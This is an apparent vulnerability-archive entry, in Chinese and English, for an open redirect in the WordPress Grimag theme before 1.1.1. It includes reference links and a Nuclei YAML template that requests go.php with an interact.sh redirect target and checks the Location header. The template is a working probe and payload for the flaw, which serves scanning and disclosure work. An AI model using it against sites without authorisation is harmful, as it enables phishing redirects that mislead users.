---
title: 'wp-grimag-open-redirect: WordPress Grimag <1.1.1 - Open Redirection'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Grimag
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-grimag-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/Slk6VfqaA3i3uKbLiGOrfalqWAXnNqkNi3QAEz9YpXsapnmn4e32-0iJr47W2rqLQGGrswXKdlvY9o897ygnRrFhE6vBAlmHnj6GmGY_VuM
references:
- https://wpscan.com/vulnerability/db319d4c-7de6-4d36-90e9-86de82e9c03a/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-grimag-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Grimag/grimag-110-open-redirection
- https://s4e.io/tools/wordpress-grimag-open-redirect
- https://cxsecurity.com/issue/WLB-2020030138
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Grimag
- https://seguridadwp.es/vulnerabilidades-wp/2014/06/grimag-grimag-1-1-0-open-redirection-17905f6e
- https://really-simple-ssl.com/vulnerability/fd69c801-8995-4624-85a6-80bf752b738a/
---

# wp-grimag-open-redirect: WordPress Grimag <1.1.1 - Open Redirection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Slk6VfqaA3i3uKbLiGOrfalqWAXnNqkNi3QAEz9YpXsapnmn4e32-0iJr47W2rqLQGGrswXKdlvY9o897ygnRrFhE6vBAlmHnj6GmGY_VuM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Grimag
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Grimag theme before 1.1.1 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: wp-grimag-open-redirect

info:
  name: WordPress Grimag <1.1.1 - Open Redirection
  author: 0x_Akoko
  severity: medium
  description: WordPress Grimag theme before 1.1.1 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: Fixed in 1.1.1.
  reference:
    - https://wpscan.com/vulnerability/db319d4c-7de6-4d36-90e9-86de82e9c03a
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wp-theme,redirect,wpscan,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/Grimag/go.php?https://interact.sh"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4b0a00483046022100a2f2ffce99ebd46325353f4de4799abdc4b7aa1d37efff0e4ef5b2ca8ae6ecce022100ecaea743ab356dd0ad0ef8ef3109ecc8992c5ca80a69f35419c3799baa7d3724:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-grimag-open-redirect-wordpress-grimag-1-1-1-open-redirection.yaml`](../../pocs/2025/2025_wp-grimag-open-redirect-wordpress-grimag-1-1-1-open-redirection.yaml)


## 参考链接

- https://wpscan.com/vulnerability/db319d4c-7de6-4d36-90e9-86de82e9c03a/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-grimag-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Grimag/grimag-110-open-redirection
- https://s4e.io/tools/wordpress-grimag-open-redirect
- https://cxsecurity.com/issue/WLB-2020030138
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/Grimag
- https://seguridadwp.es/vulnerabilidades-wp/2014/06/grimag-grimag-1-1-0-open-redirection-17905f6e
- https://really-simple-ssl.com/vulnerability/fd69c801-8995-4624-85a6-80bf752b738a/
